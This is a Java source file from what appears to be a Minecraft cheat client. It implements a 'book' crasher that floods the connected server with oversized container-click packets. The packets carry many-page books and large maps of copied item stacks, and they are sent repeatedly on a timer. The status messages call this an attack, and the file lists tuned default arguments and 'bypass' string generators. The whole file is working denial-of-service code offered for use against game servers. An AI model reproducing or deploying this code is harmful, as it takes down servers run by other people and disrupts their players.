package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.Optional;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicInteger;
import net.minecraft.nbt.CompoundTag;
import net.minecraft.nbt.ListTag;
import net.minecraft.nbt.StringTag;
import net.minecraft.nbt.Tag;
import net.minecraft.network.protocol.game.ServerboundContainerClickPacket;
import net.minecraft.world.inventory.ClickType;
import net.minecraft.world.item.Items;
import us.whitedev.crashers.Crasher;
import us.whitedev.gui.clickgui.ClickGui;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.protocol.XynisProtocol;
import us.whitedev.protocol.components.data.DataComponents;
import us.whitedev.protocol.components.data.impl.DataWritableBookContent;
import us.whitedev.protocol.components.data.impl.DataWrittenBookContent;
import us.whitedev.protocol.components.data.impl.Filterable;
import us.whitedev.protocol.components.objects.ItemStack;
import us.whitedev.protocol.components.objects.ItemType;
import us.whitedev.protocol.packets.PacketCodec;
import us.whitedev.protocol.packets.play.PacketContainerClick;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

public class Strong1
implements Crasher {
    private static final String METHOD_NAME = "Strong1";
    private boolean enabled = false;
    private ScheduledExecutorService executorService;

    @Override
    public void onMethod(String[] args) {
        PacketContainerClick dataPacket;
        ServerboundContainerClickPacket nbtPacket;
        int packets = Integer.parseInt(args[2]);
        int chars = Integer.parseInt(args[3]);
        int pages = Integer.parseInt(args[4]);
        boolean emptyStack = args[5].equals("true");
        String genType = args[6].toLowerCase(Locale.ROOT);
        String bookType = args[7].toLowerCase(Locale.ROOT);
        int mapSize = Integer.parseInt(args[8]);
        long threadSleep = Long.parseLong(args[9]);
        int loopAmount = Integer.parseInt(args[10]);
        this.setEnabled(true);
        if (this.executorService != null && !this.executorService.isShutdown()) {
            this.executorService.shutdownNow();
            msgHelper.sendMessage("Previous attack &cstopped&7!", true);
        }
        msgHelper.sendMessage("Starting crashing with &f" + (ClickGui.IS_VISIBLE ? this.getName() : "******"), true);
        int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();
        if (XynisProtocol.SUPPORTED_PROTOCOLS.contains(protocol)) {
            nbtPacket = null;
            dataPacket = this.getDataBookPacket(pages, chars, genType, bookType, mapSize, emptyStack, protocol);
        } else {
            dataPacket = null;
            nbtPacket = this.getNBTBookPacket(pages, chars, genType, bookType, mapSize, emptyStack);
        }
        AtomicInteger check = new AtomicInteger(0);
        this.executorService = Executors.newSingleThreadScheduledExecutor();
        Runnable clickTask = () -> {
            if (!this.enabled || check.get() == loopAmount || mc.getConnection() == null || !mc.getConnection().getConnection().isConnected()) {
                this.executorService.shutdown();
                this.setEnabled(false);
                msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
            } else if (dataPacket != null) {
                PacketCodec.sendPacket(dataPacket, packets);
            } else {
                for (int i = 0; i < packets; ++i) {
                    PacketHelper.send(nbtPacket);
                }
            }
            check.getAndIncrement();
        };
        this.executorService.scheduleAtFixedRate(clickTask, 0L, threadSleep, TimeUnit.MILLISECONDS);
    }

    private ServerboundContainerClickPacket getNBTBookPacket(int pages, int chars, String genType, String bookType, int mapSize, boolean emptyStack) {
        StringBuilder s = new StringBuilder();
        s.append(bypassHelper.generateString(chars, genType));
        CompoundTag comp = new CompoundTag();
        ListTag list = new ListTag();
        for (int i = 0; i < pages; ++i) {
            list.add(new StringTag(s.toString()));
        }
        comp.putString("author", "0whitedev");
        comp.putString("title", "madeq");
        comp.putByte("resolved", (byte)1);
        comp.put("pages", list);
        net.minecraft.world.item.ItemStack itemStack = new net.minecraft.world.item.ItemStack(bookType.equals("normal") ? Items.WRITABLE_BOOK : Items.WRITTEN_BOOK, 1, Optional.of(comp));
        Int2ObjectOpenHashMap<net.minecraft.world.item.ItemStack> int2objectmap = new Int2ObjectOpenHashMap<net.minecraft.world.item.ItemStack>();
        for (int j = 0; j < mapSize; ++j) {
            int2objectmap.put(j, itemStack.copy());
        }
        System.out.println(int2objectmap.size());
        return new ServerboundContainerClickPacket(0, 0, 20, 0, ClickType.PICKUP_ALL, emptyStack ? net.minecraft.world.item.ItemStack.EMPTY : itemStack, int2objectmap);
    }

    private PacketContainerClick getDataBookPacket(int pages, int chars, String genType, String bookType, int mapSize, boolean emptyStack, int protocol) {
        if (bookType.equals("normal")) {
            StringBuilder s = new StringBuilder();
            s.append(bypassHelper.generateString(chars, genType));
            ArrayList<Filterable<String>> pagesList = new ArrayList<Filterable<String>>();
            for (int i = 0; i < pages; ++i) {
                pagesList.add(new Filterable<Object>(s.toString(), null));
            }
            DataWritableBookContent dataWritableBookContent = new DataWritableBookContent(pagesList);
            DataComponents dataComponents = new DataComponents();
            dataComponents.put(dataWritableBookContent);
            ItemStack itemStack = new ItemStack(ItemType.WRITABLE_BOOK.getId(protocol), 1, dataComponents);
            Int2ObjectOpenHashMap<ItemStack> int2objectmap = new Int2ObjectOpenHashMap<ItemStack>();
            for (int j = 0; j < mapSize; ++j) {
                int2objectmap.put(j, itemStack);
            }
            return new PacketContainerClick(protocol, 0, 1, 10, PacketContainerClick.ContainerActionType.CLICK_ITEM, PacketContainerClick.ContainerAction.RIGHT_CLICK, emptyStack ? new ItemStack(0, 0, null) : itemStack, int2objectmap);
        }
        CompoundTag pageText = bypassHelper.convert(bypassHelper.generateString(chars, genType));
        ArrayList<Filterable<Tag>> pagesList = new ArrayList<Filterable<Tag>>();
        for (int i = 0; i < pages; ++i) {
            pagesList.add(new Filterable<Object>(pageText, null));
        }
        DataWrittenBookContent dataWrittenBookContent = new DataWrittenBookContent(new Filterable<Object>("madeq", null), "0whitedev", 1, pagesList, true);
        DataComponents dataComponents = new DataComponents();
        dataComponents.put(dataWrittenBookContent);
        ItemStack itemStack = new ItemStack(ItemType.WRITTEN_BOOK.getId(protocol), 1, dataComponents);
        Int2ObjectOpenHashMap<ItemStack> int2objectmap = new Int2ObjectOpenHashMap<ItemStack>();
        for (int j = 0; j < mapSize; ++j) {
            int2objectmap.put(j, itemStack);
        }
        return new PacketContainerClick(protocol, 0, 1, 10, PacketContainerClick.ContainerActionType.CLICK_ITEM, PacketContainerClick.ContainerAction.RIGHT_CLICK, emptyStack ? new ItemStack(0, 0, null) : itemStack, int2objectmap);
    }

    @Override
    public String getName() {
        return METHOD_NAME;
    }

    @Override
    public boolean getEnabled() {
        return this.enabled;
    }

    @Override
    public void setEnabled(boolean bool) {
        this.enabled = bool;
    }

    @Override
    public List<OptionUtil> getOptions() {
        return List.of(new OptionUtil("Packets", OptionType.INTEGER), new OptionUtil("Chars", OptionType.INTEGER), new OptionUtil("Pages", OptionType.INTEGER), new OptionUtil("Empty Stack", OptionType.BOOLEAN), new OptionUtil("Generator", OptionType.LIST, new String[]{"Default", "Boost1", "Boost2", "Modern1", "Modern2", "Hard"}), new OptionUtil("Item", OptionType.LIST, new String[]{"Normal", "Saved"}), new OptionUtil("Map Size", OptionType.INTEGER), new OptionUtil("Thread Sleep", OptionType.INTEGER), new OptionUtil("Loop Amount", OptionType.INTEGER));
    }

    @Override
    public String getArgsUsage() {
        return "packets[2599], chars[100], pages[10], empty-stack[false], generator[modern], item[saved], map-size[46], thread-sleep[1500(milliseconds)], loop-amount[10]";
    }

    @Override
    public String getDescription() {
        return "WClick Crasher [book]";
    }
}
